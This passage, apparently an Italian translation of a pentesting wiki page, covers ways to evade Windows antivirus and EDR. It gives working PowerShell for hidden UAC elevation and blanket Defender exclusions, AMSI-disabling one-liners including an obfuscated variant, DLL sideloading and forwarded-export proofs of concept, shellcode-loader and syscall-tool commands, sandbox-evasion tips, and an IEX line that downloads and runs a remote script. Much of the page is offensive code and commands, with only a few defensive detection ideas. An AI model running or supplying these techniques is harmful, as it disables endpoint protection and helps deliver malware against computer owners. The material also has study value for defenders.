# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Elusione degli antivirus (AV)

{{#include ../banners/hacktricks-training.md}}

**Questa pagina è stata scritta inizialmente da** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Arrestare Defender

- [defendnot](https://github.com/es3n1n/defendnot): uno strumento per impedire il funzionamento di Windows Defender.
- [no-defender](https://github.com/es3n1n/no-defender): uno strumento per impedire il funzionamento di Windows Defender simulando la presenza di un altro antivirus.
- [Disabilitare Defender se si è amministratori](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Esca UAC in stile programma di installazione prima di manomettere Defender

I loader pubblici che si spacciano spesso per trucchi di gioco vengono distribuiti come programmi di installazione Node.js/Nexe non firmati, che per prima cosa **chiedono all'utente di concedere privilegi elevati** e solo dopo neutralizzano Defender. Il flusso è semplice:

1. Verificano la presenza di privilegi amministrativi con `net session`. Il comando riesce solo se chi lo esegue dispone di diritti di amministratore; un errore indica quindi che il loader è in esecuzione come utente standard.
2. Si riavviano immediatamente usando il verbo `RunAs`, per attivare la consueta richiesta di conferma UAC mantenendo la riga di comando originale.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Le vittime credono già di installare software “craccato”, quindi di solito accettano la richiesta, concedendo al malware i privilegi necessari per modificare i criteri di Defender.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Esclusioni generalizzate di `MpPreference` per ogni lettera di unità

Una volta ottenuti i privilegi elevati, le catene in stile GachiLoader massimizzano i punti ciechi di Defender invece di arrestare direttamente il servizio. Il loader termina innanzitutto il processo di controllo dell'interfaccia grafica (`taskkill /F /IM SecHealthUI.exe`) e poi aggiunge **esclusioni estremamente ampie** , rendendo impossibile la scansione di ogni profilo utente, directory di sistema e disco rimovibile:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Osservazioni principali:

- Il ciclo esamina ogni file system montato (D:\, E:\, chiavette USB e così via), così che **qualsiasi payload futuro salvato in qualsiasi punto del disco venga ignorato**.
- L'esclusione dell'estensione `.sys` è preventiva: gli aggressori si riservano la possibilità di caricare in seguito driver non firmati senza dover intervenire di nuovo su Defender.
- Tutte le modifiche vengono applicate in `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, consentendo alle fasi successive di verificare che le esclusioni persistano o di ampliarle senza dover riattivare l'UAC.

Poiché nessun servizio di Defender viene arrestato, i controlli superficiali sullo stato continuano a indicare che “l'antivirus è attivo”, anche se l'ispezione in tempo reale non esamina mai quei percorsi.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Metodologia di elusione degli antivirus**

Attualmente, gli antivirus utilizzano metodi diversi per stabilire se un file è dannoso: rilevamento statico, analisi dinamica e, per gli EDR più avanzati, analisi comportamentale.

### <span class="translation-source-anchor" id="static-detection"></span>**Rilevamento statico**

Il rilevamento statico consiste nell'individuare stringhe note come dannose o sequenze di byte in un file binario o in uno script, oltre che nell'estrarre informazioni dal file stesso (ad es. descrizione del file, nome dell'azienda, firme digitali, icona, checksum ecc.). Ciò significa che l'uso di strumenti pubblici noti può farvi individuare più facilmente, perché probabilmente sono già stati analizzati e segnalati come dannosi. Esistono alcuni modi per aggirare questo tipo di rilevamento:

- **Crittografia**

Se si cifra il binario, gli antivirus non potranno rilevare il programma, ma sarà necessario un qualche tipo di loader per decrittarlo ed eseguirlo in memoria.

- **Offuscamento**

A volte basta modificare alcune stringhe nel binario o nello script per superare i controlli antivirus, ma può richiedere molto tempo, a seconda di ciò che si cerca di offuscare.

- **Strumenti personalizzati**

Se sviluppi strumenti personalizzati, non esisteranno firme dannose note, ma serviranno molto tempo e impegno.

> [!TIP]
> Un buon modo per verificare il rilevamento statico di Windows Defender è usare [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). In pratica, suddivide il file in più segmenti e chiede a Defender di analizzarli uno per uno; così può indicare esattamente quali stringhe o byte nel binario vengono segnalati.

Ti consiglio vivamente di dare un'occhiata a questa [playlist di YouTube](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) sull'elusione pratica dei sistemi antivirus.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Test offline delle caratteristiche PE per classificatori statici

I byte di un payload compresso o cifrato sono solo uno degli input di un classificatore statico. EMBER2024 estrae caratteristiche PE, tra cui importazioni, esportazioni, sezioni, intestazioni e dati Authenticode.<sup>[[48]](#references)</sup> In un esperimento con un loader, l'aggiunta di 141 importazioni dall'aspetto innocuo ha ridotto del 93% il punteggio di rischio di EMBER2024, mentre le importazioni associate al malware lo hanno aumentato. Questo risultato vale per quel modello e quei campioni, non rappresenta un metodo affidabile per aggirare uno specifico prodotto AV/EDR.<sup>[[50]](#references)</sup>

Per un test autorizzato di un loader, mantieni costanti il payload e il percorso di esecuzione, modifica una sola variabile di build prevista per ciascuna variante e confronta i punteggi offline. Esamina le caratteristiche PE risultanti, perché una modifica alla build può influire su più gruppi di caratteristiche.<sup>[[49]](#references)[[50]](#references)</sup> Per mantenere le importazioni previste nella IAT, chiama le API Win32 scelte da codice raggiungibile. Varia la selezione e distribuisci i punti di chiamata tra le build, invece di creare una funzione fissa di camuffamento che potrebbe diventare una firma. L'esperimento ha inoltre rilevato punteggi inferiori con la firma del codice valida, voci di esportazione e un maggior numero di funzioni che ampliano `.pdata`; la firma non valida ha avuto scarso effetto, e l'effetto di `.pdata` è stato modesto.<sup>[[50]](#references)</sup>

Il pacchetto `thrember` fornisce l'estrazione delle caratteristiche e modelli di benchmark. Dopo averlo installato, usa `thrember.download_models("models")` con una directory `models` già esistente, quindi esegui il classificatore dalla directory superiore: la funzione di download modifica la directory di lavoro corrente. Il classificatore PE può assegnare un punteggio a una directory di build senza inviarle a un servizio di scansione:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Mantieni fisse le versioni del modello e dell'estrattore di caratteristiche durante il confronto. Un punteggio offline inferiore mostra solo la reazione di questo classificatore al binario modificato; non dimostra l'elusione dell'analisi comportamentale, dell'emulazione, o del diverso modello di un fornitore.<sup>[[49]](#references)[[50]](#references)</sup> Per [il polimorfismo per build e il camuffamento del binario esterno nei payload virtualizzati](virtualized-payload-execution.md#camouflaging-the-outer-go-executable), consulta il modello di esecuzione separato.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Analisi dinamica**

L'analisi dinamica consiste nel fatto che l'antivirus esegue il tuo binario in una sandbox e osserva eventuali attività dannose (ad esempio, tentativi di decrittare e leggere le password del browser, eseguire un minidump di LSASS e così via). Questa parte può essere un po' più complicata da gestire, ma ecco alcune cose che puoi fare per eludere le sandbox.

- **Attendere prima dell'esecuzione** A seconda di come viene implementato, può essere un ottimo modo per aggirare l'analisi dinamica dell'antivirus. Gli antivirus hanno pochissimo tempo per analizzare i file, così da non interrompere il flusso di lavoro dell'utente; pertanto, le attese prolungate possono compromettere l'analisi dei binari. Il problema è che molte sandbox degli antivirus possono semplicemente saltare l'attesa, a seconda di come è implementata.
- **Controllare le risorse della macchina** In genere, le sandbox dispongono di risorse molto limitate (ad esempio, meno di 2 GB di RAM), altrimenti potrebbero rallentare la macchina dell'utente. Puoi anche sbizzarrirti: per esempio, controllare la temperatura della CPU o persino la velocità delle ventole; non tutto sarà implementato nella sandbox.
- **Controlli specifici della macchina** Se vuoi prendere di mira un utente la cui workstation è aggiunta al dominio "contoso.local", puoi controllare il dominio del computer per verificare che corrisponda a quello specificato; in caso contrario, puoi far terminare il programma.

A quanto pare, il nome del computer della sandbox di Microsoft Defender è HAL9TH. Puoi quindi verificare il nome del computer nel malware prima dell'esecuzione: se corrisponde a HAL9TH, significa che ti trovi nella sandbox di Defender e puoi far terminare il programma.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>fonte: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Altri ottimi consigli di [@mgeeky](https://twitter.com/mariuszbit) per eludere le sandbox

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Discord di Red Team VX</a> canale #malware-dev</p></figcaption></figure>

Come abbiamo già detto in questo post, gli **strumenti pubblici** prima o poi **verranno rilevati**; quindi, dovresti chiederti:

Per esempio, se vuoi estrarre LSASS, **hai davvero bisogno di usare mimikatz**? Oppure potresti usare un altro progetto meno conosciuto, che consenta comunque di estrarre LSASS?

La risposta giusta probabilmente è la seconda. Prendiamo mimikatz: probabilmente è uno dei malware più segnalati dagli antivirus e dagli EDR, se non il più segnalato. Anche se il progetto in sé è fantastico, è un incubo da usare per aggirare gli antivirus; quindi, cerca semplicemente delle alternative per ottenere ciò che ti serve.

> [!TIP]
> Quando modifichi i payload per eludere i rilevamenti, assicurati di **disattivare l'invio automatico dei campioni** in Defender e, per favore, sul serio, **NON CARICARLI SU VIRUSTOTAL** se il tuo obiettivo è eludere i rilevamenti nel lungo periodo. Se vuoi verificare se un particolare antivirus rileva il tuo payload, installalo in una macchina virtuale, prova a disattivare l'invio automatico dei campioni e testalo lì finché non sei soddisfatto del risultato.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE e DLL

Quando possibile, **privilegia sempre l'uso delle DLL per l'elusione dei rilevamenti**. In base alla mia esperienza, i file DLL vengono in genere **rilevati molto meno** e analizzati meno; è quindi un semplice espediente per evitare il rilevamento in alcuni casi (naturalmente, se il tuo payload può essere eseguito come DLL).

Come si vede in questa immagine, un payload DLL di Havoc ha un tasso di rilevamento di 4/26 su antiscan.me, mentre il payload EXE ha un tasso di rilevamento di 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>Confronto su antiscan.me tra un payload EXE standard di Havoc e un payload DLL standard di Havoc</p></figcaption></figure>

Ora mostreremo alcuni trucchi per usare i file DLL e passare molto più inosservati.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>Sideloading e proxying delle DLL

Il **sideloading delle DLL** sfrutta l'ordine di ricerca delle DLL usato dal loader, collocando fianco a fianco l'applicazione vittima e i payload dannosi.

Puoi individuare i programmi vulnerabili al sideloading delle DLL usando [Siofra](https://github.com/Cybereason/siofra) e il seguente script PowerShell:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Questo comando mostrerà l’elenco dei programmi vulnerabili al DLL hijacking all’interno di "C:\Program Files\\" e dei file DLL che tentano di caricare.

Ti consiglio vivamente di **esplorare da solo i programmi vulnerabili al DLL hijacking/sideloading**: se eseguita correttamente, questa tecnica è piuttosto furtiva, ma se usi programmi noti pubblicamente per il DLL sideloading, potresti farti scoprire facilmente.

Il semplice posizionamento di una DLL dannosa con il nome che un programma si aspetta di caricare non farà caricare il tuo payload, perché il programma si aspetta che nella DLL siano presenti alcune funzioni specifiche. Per risolvere questo problema, useremo un’altra tecnica chiamata **DLL proxying/forwarding**.

Il **DLL proxying** inoltra le chiamate che un programma effettua dalla DLL proxy (e dannosa) alla DLL originale, preservando così le funzionalità del programma e consentendo al contempo di gestire l’esecuzione del tuo payload.

Userò il progetto [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) di [@flangvik](https://twitter.com/Flangvik/)

Ecco i passaggi che ho seguito:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

L’ultimo comando ci fornirà 2 file: un modello di codice sorgente per la DLL e la DLL originale rinominata.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Ecco i risultati:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Sia il nostro shellcode (codificato con [SGN](https://github.com/EgeBalci/sgn)) sia la DLL proxy hanno un tasso di rilevamento di 0/26 su [antiscan.me](https://antiscan.me)! Direi che è un successo.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Ti **consiglio vivamente** di guardare il VOD su Twitch di [S3cur3Th1sSh1t](https://www.twitch.tv/videos/1644171543) sul DLL sideloading e anche il [video di ippsec](https://www.youtube.com/watch?v=3eROsG_WNpE) per approfondire ulteriormente gli argomenti di cui abbiamo parlato.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Abuso degli export inoltrati (ForwardSideLoading)

I moduli PE di Windows possono esportare funzioni che in realtà sono "forwarder": invece di puntare al codice, la voce di esportazione contiene una stringa ASCII nella forma `TargetDll.TargetFunc`. Quando un chiamante risolve l’export, il loader di Windows:

- Carica `TargetDll` se non è già stato caricato
- Risolve `TargetFunc` al suo interno

Comportamenti chiave da comprendere:
- Se `TargetDll` è una KnownDLL, viene fornita dallo spazio dei nomi protetto KnownDLLs (ad es. ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Se `TargetDll` non è una KnownDLL, viene utilizzato il normale ordine di ricerca delle DLL, che include la directory del modulo che sta eseguendo la risoluzione del forward.

Questo consente una tecnica di sideloading indiretto: trovare una DLL firmata che esporti una funzione inoltrata a un modulo il cui nome non corrisponde a una KnownDLL, quindi collocare la DLL firmata nella stessa directory di una DLL controllata dall’aggressore, con il nome esatto del modulo di destinazione inoltrato. Quando viene richiamato l’export inoltrato, il loader risolve il forward e carica la tua DLL dalla stessa directory, eseguendo il tuo DllMain.<sup>[[13]](#references)</sup>

Esempio osservato su Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` non è una KnownDLL, quindi viene risolta tramite il normale ordine di ricerca.

PoC (copia e incolla):
1) Copia la DLL di sistema firmata in una cartella scrivibile
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Inserisci una DLL `NCRYPTPROV.dll` dannosa nella stessa cartella. Per eseguire codice è sufficiente un DllMain minimale; non è necessario implementare la funzione inoltrata per attivare DllMain.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Innesca il forwarder con un LOLBin firmato:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Comportamento osservato:
- rundll32 (firmato) carica il file side-by-side `keyiso.dll` (firmato)
- Durante la risoluzione di `KeyIsoSetAuditingInterface`, il loader segue il forwarder fino a `NCRYPTPROV.SetAuditingInterface`
- Il loader carica quindi `NCRYPTPROV.dll` da `C:\test` ed esegue il relativo `DllMain`
- Se `SetAuditingInterface` non è implementata, riceverai un errore "API mancante" solo dopo che `DllMain` è già stato eseguito

Suggerimenti per la ricerca:
- Concentrati sui forwarder di esportazione il cui modulo di destinazione non è un KnownDLL. I KnownDLL sono elencati in `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Puoi enumerare i forwarder di esportazione con strumenti come:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Consulta l'inventario dei forwarder di Windows 11 per cercare possibili candidati: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Idee per il rilevamento e la difesa:
- Monitora i LOLBin (ad es. rundll32.exe) che caricano DLL firmate da percorsi non di sistema, seguiti dal caricamento di DLL non KnownDLL con lo stesso nome base da quella directory
- Genera un avviso per catene di processi/moduli come: `rundll32.exe` → `keyiso.dll` non di sistema → `NCRYPTPROV.dll` in percorsi scrivibili dall'utente
- Applica criteri di integrità del codice (WDAC/AppLocker) e nega le autorizzazioni di scrittura ed esecuzione nelle directory delle applicazioni

## <span class="translation-source-anchor" id="freeze"></span>[**Blocca**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Puoi usare Freeze per caricare ed eseguire il tuo shellcode in modo furtivo.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> L'evasione è un continuo gioco del gatto e del topo: ciò che funziona oggi potrebbe essere rilevato domani, quindi non affidarti mai a un solo strumento e, se possibile, prova a concatenare più tecniche di evasione.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Chiamate di sistema dirette/indirette e risoluzione SSN (SysWhispers4)

Gli EDR spesso installano **hook inline in modalità utente** sugli stub delle chiamate di sistema di `ntdll.dll`. Per aggirare questi hook, puoi generare stub di chiamata di sistema **diretti** o **indiretti** che caricano il **SSN** (System Service Number) corretto e passano alla modalità kernel senza eseguire l'entry point dell'esportazione intercettata.<sup>[[32]](#references)</sup>

**Opzioni di invocazione:**
- **Diretta (incorporata)**: emette un'istruzione `syscall`/`sysenter`/`SVC #0` nello stub generato (senza accedere a un'esportazione di `ntdll`).
- **Indiretta**: salta a un gadget `syscall` esistente all'interno di `ntdll`, così che la transizione al kernel sembri provenire da `ntdll` (utile per eludere i controlli euristici); la modalità **indiretta randomizzata** sceglie un gadget da un insieme a ogni chiamata.
- **Ricerca dell'egg**: evita di incorporare su disco la sequenza opcode statica `0F 05`; risolvi una sequenza di chiamata di sistema durante l'esecuzione.

**Strategie per la risoluzione degli SSN resistenti agli hook:**
- **FreshyCalls (ordinamento per VA)**: deduce gli SSN ordinando gli stub delle chiamate di sistema in base all'indirizzo virtuale, anziché leggendo i byte degli stub.
- **SyscallsFromDisk**: mappa una copia pulita di `\KnownDlls\ntdll.dll`, legge gli SSN dalla sua sezione `.text`, quindi la smappa (aggira tutti gli hook in memoria).
- **RecycledGate**: combina la deduzione degli SSN tramite ordinamento per VA con la convalida degli opcode quando lo stub è pulito; se è sottoposto a hook, ricorre alla deduzione tramite VA.
- **Breakpoint hardware**: imposta DR0 sull'istruzione `syscall` e usa un VEH per acquisire l'SSN da `EAX` durante l'esecuzione, senza analizzare byte sottoposti a hook.

Esempio di utilizzo di SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Quando si analizzano gli export di syscall di `ntdll` x64 puliti per ricavare un SSN, si devono accettare sia `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) sia la stessa sequenza preceduta da `F3 0F 1E FA` (`endbr64`). Quest'ultimo è uno stub con prefisso CET: un parser che presume che l'SSN si trovi sempre a un offset fisso non lo rileverà. Se l'inizializzazione delle syscall indirette non riesce e il loader ricorre a `GetProcAddress`, le chiamate tramite questi export potrebbero nuovamente incontrare hook in modalità utente.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Export di syscall alternativi in `tprtdll.dll`

Il progetto indica che `tprtdll.dll` è una DLL firmata da Microsoft presente in `C:\Windows\System32\` a partire dalla build 26100 di Windows 11. Gli indirizzi del suo codice sono distinti da quelli di `ntdll.dll`, quindi un hook che modifica solo un entrypoint di syscall di `ntdll` non modifica il corrispondente stub di `tprtdll`. A differenza dei metodi di risoluzione degli SSN descritti sopra, questo approccio carica `tprtdll.dll` e chiama direttamente un export `Nt*` o `Zw*` disponibile tramite `GetProcAddress`. Verificare che la DLL e gli export richiesti siano disponibili e usare i prototipi NT appropriati.<sup>[[55]](#references)</sup>

La PoC di auto-iniezione usa `tprtdll!NtAllocateVirtualMemoryEx` per allocare memoria RW, copia i byte con `memcpy` e modifica la regione in RX con `tprtdll!ZwProtectVirtualMemory`, quindi avvia un thread con `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> La variante tra processi richiede un handle accessibile del processo di destinazione e usa `WriteProcessMemory` per la copia.<sup>[[57]](#references)</sup> L'inventario degli export del progetto non include `NtOpenProcess`, `NtWriteVirtualMemory` e `NtCreateThreadEx`; pertanto, non tutte le operazioni di iniezione possono usare un export alternativo.<sup>[[55]](#references)</sup>

La PoC non dimostra che `RtlCreateUserThread` sia uno stub di syscall diretto né che le sue chiamate interne evitino gli hook di `ntdll` solo perché l'export è stato risolto da `tprtdll`.<sup>[[56]](#references)</sup> L'esempio tra processi include anche gli indirizzi di `WinExec` e `ExitThread` risolti nel processo iniettore; affinché il payload dell'esempio funzioni, tali indirizzi devono essere validi nel processo di destinazione.<sup>[[57]](#references)</sup>

Questo aggira soltanto gli hook limitati ai corrispondenti export di `ntdll`; non nasconde le syscall al monitoraggio a livello kernel.<sup>[[55]](#references)</sup> Per una tecnica di iniezione che evita invece le scritture remote e la creazione di nuovi thread, vedere [Chiamata tramite nome del thread e dirottamento di un thread in attesa](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (interfaccia di scansione antimalware)

AMSI è stato creato per contrastare il «[malware fileless](https://en.wikipedia.org/wiki/Fileless_malware)». Inizialmente, gli antivirus erano in grado di analizzare solo i **file su disco**; quindi, se si riuscivano a eseguire payload **direttamente in memoria**, l'antivirus non poteva fare nulla per impedirlo, perché non disponeva di visibilità sufficiente.

La funzionalità AMSI è integrata nei seguenti componenti di Windows.

- Controllo dell'account utente (UAC) (elevazione di EXE, COM, MSI o installazione di ActiveX)
- PowerShell (script, uso interattivo e valutazione dinamica del codice)
- Windows Script Host (wscript.exe e cscript.exe)
- JavaScript e VBScript
- Macro VBA di Office

Consente alle soluzioni antivirus di esaminare il comportamento degli script esponendone il contenuto in una forma non crittografata e non offuscata.

L'esecuzione di `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` produrrà il seguente avviso in Windows Defender.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Notate come anteponga `amsi:` e poi il percorso dell'eseguibile da cui è stato eseguito lo script, in questo caso powershell.exe

Non abbiamo scritto alcun file su disco, ma siamo comunque stati rilevati in memoria a causa di AMSI.

Inoltre, a partire da **.NET 4.8**, anche il codice C# viene eseguito tramite AMSI. Questo riguarda persino `Assembly.Load(byte[])` per caricare codice da eseguire in memoria. Ecco perché, per l'esecuzione in memoria, si consiglia di usare versioni precedenti di .NET (come la 4.7.2 o inferiori) se si vuole eludere AMSI.

Esistono un paio di modi per aggirare AMSI:

- **Offuscamento**

Poiché AMSI si basa principalmente sui rilevamenti statici, modificare gli script che si tenta di caricare può essere un buon modo per eludere il rilevamento.

Tuttavia, AMSI è in grado di deoffuscare gli script anche se hanno più livelli, quindi l'offuscamento potrebbe essere una scelta sbagliata, a seconda di come viene eseguito. Questo rende l'elusione tutt'altro che semplice. A volte, però, basta cambiare un paio di nomi di variabili per risolvere il problema: tutto dipende da quanto qualcosa è stato segnalato.

- **Elusione di AMSI**

Poiché AMSI viene implementato caricando una DLL nel processo di powershell (e anche di cscript.exe, wscript.exe ecc.), è facile manometterla persino con un utente senza privilegi. A causa di questa falla nell'implementazione di AMSI, i ricercatori hanno trovato diversi modi per eludere la scansione di AMSI.

**Provocare un errore**

Forzare l'inizializzazione di AMSI a non riuscire (amsiInitFailed) impedirà l'avvio della scansione per il processo corrente. La tecnica è stata divulgata inizialmente da [Matt Graeber](https://twitter.com/mattifestation) e Microsoft ha sviluppato una firma per impedirne un uso più ampio.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

È bastata una sola riga di codice PowerShell per rendere inutilizzabile AMSI nel processo PowerShell corrente. Naturalmente, questa riga è stata segnalata da AMSI stessa, quindi è necessario modificarla per usare questa tecnica.

Ecco una versione modificata dell'elusione di AMSI che ho preso da questo [Gist di GitHub](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db).

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Tenete presente che probabilmente verrà segnalata una volta pubblicato questo post, quindi non dovreste pubblicare codice se il vostro obiettivo è rimanere inosservati.

**Modifica della memoria**

Questa tecnica è stata scoperta inizialmente da [@RastaMouse](https://twitter.com/_RastaMouse/) e consiste nel trovare l'indirizzo della funzione "AmsiScanBuffer" in amsi.dll (responsabile della scansione dell'input fornito dall'utente) e sovrascriverlo con istruzioni che restituiscono il codice E_INVALIDARG; in questo modo, il risultato della scansione effettiva sarà 0, interpretato come un esito pulito.

> [!TIP]
> Per una spiegazione più dettagliata, consulta [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/).

Esistono anche molte altre tecniche per eludere AMSI con PowerShell: per saperne di più, consulta [**questa pagina**](basic-powershell-for-pentesters/index.html#amsi-bypass) e [**questo repository**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell).

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>Furto di ScriptBlock PowerShell tramite nodi AST non corrispondenti

Un `ScriptBlockAst` di PowerShell può combinare l’**estensione sorgente** di un blocco analizzato con l’**`EndBlock` eseguibile** di un altro.<sup>[[58]](#references)[[59]](#references)</sup> AMSI e la registrazione dei blocchi di script possono ricevere l’estensione innocua mentre PowerShell compila le istruzioni sostituite.<sup>[[58]](#references)</sup> A differenza delle patch a `amsi.dll` descritte sopra, questa tecnica non modifica AMSI.<sup>[[58]](#references)</sup> La discrepanza riguarda il blocco di script creato ad arte, non gli script successivi nel processo.<sup>[[58]](#references)</sup>

Il seguente esempio innocuo crea questa discrepanza ed esegue il risultato. L’estensione contiene `Hello`; il blocco finale copiato esegue invece `World`.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Gli snippet PowerShell pubblicati creano `$sb` ma **non** lo eseguono; per mostrare la discrepanza in questo esempio autonomo è necessario `& $sb`. L’inizializzazione inutilizzata di `System.Net.WebClient` non fa parte del meccanismo AST.<sup>[[59]](#references)[[60]](#references)</sup> La registrazione dei blocchi di script può registrare testo fuorviante, ma la registrazione dei moduli può comunque rivelare i comandi eseguiti.<sup>[[58]](#references)[[60]](#references)</sup> Non si tratta di un’elusione completa della registrazione. Il [diverso esempio relativo ai moduli PowerShell e alla risoluzione dei cmdlet](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) ha prerequisiti differenti.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Reindirizzamento del puntatore di scansione COM di AMSI anziché applicare patch a `AmsiScanBuffer`

